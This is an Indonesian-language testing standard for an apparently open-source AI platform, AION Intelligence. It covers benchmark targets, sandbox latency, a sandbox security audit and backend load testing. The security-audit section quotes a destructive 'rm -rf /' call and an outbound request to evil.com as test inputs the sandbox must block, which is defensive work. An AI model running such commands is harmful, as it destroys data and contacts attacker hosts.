# Standar Pengujian dan Benchmark (Testing Standard)

Sebagai platform *open-source* yang ditujukan untuk kualitas tingkat *Enterprise*, AION Intelligence tidak membuat klaim tak berdasar. Berikut adalah standar pengujian (benchmark) yang harus digunakan oleh pengembang setelah melakukan instalasi.

## 1. Uji Logika dan Pengetahuan (Teks)
Mesin LLM lokal (misal: Qwen-7B atau 72B) yang dijalankan oleh AION dievaluasi menggunakan *Language Model Evaluation Harness*.
- **MMLU (Massive Multitask Language Understanding):** Menguji pengetahuan di 57 bidang ilmu akademis. Target kompetitif AION-Garuda adalah mencetak skor **> 70%** (setara manusia rata-rata).
- **GSM8K:** Menguji penyelesaian matematika dasar (Logika SD/SMP).
- **HumanEval:** Uji coba generasi kode Python. AION CodeAgent wajib lulus *zero-shot* dengan tingkat akurasi minimal **> 65%**.

## 2. Uji Kemampuan Visual (VLM)
Integrasi Qwen-VL diuji berdasarkan kemampuan ekstraksi dan deteksi:
- **OCR (Optical Character Recognition) Accuracy:** Melakukan tes transkripsi pada pindaian buram.
- **Visual Question Answering (VQA):** Mampu mengidentifikasi jumlah objek, kerusakan, atau membaca diagram *flowchart* dengan presisi > 80%.

## 3. Uji Kinerja Sandbox (Keamanan & Latensi)
Sandbox pengeksekusi kode (`executor.py`) dievaluasi dengan matrik:
- **Latensi Cold-Start:** Docker *container* harus bisa dibuat, menjalankan kode Python sederhana, dan dihancurkan dalam waktu kurang dari **1.5 detik**.
- **Security Audit:** Uji coba menggunakan kode *malware* (misalnya injeksi `os.system("rm -rf /")` atau upaya ping keluar `import requests; requests.get("http://evil.com")`). Sandbox harus memblokir 100% upaya ini secara diam-diam.

## 4. Uji Stres Backend (Load Testing)
Menggunakan perangkat lunak uji beban seperti *Locust* atau *Apache JMeter*:
- Mengirim 10.000 koneksi WebSocket serentak ke `main.py` untuk mengukur konsumsi RAM FastAPI (Target: < 500MB RAM tambahan untuk 10.000 *idle socket*).
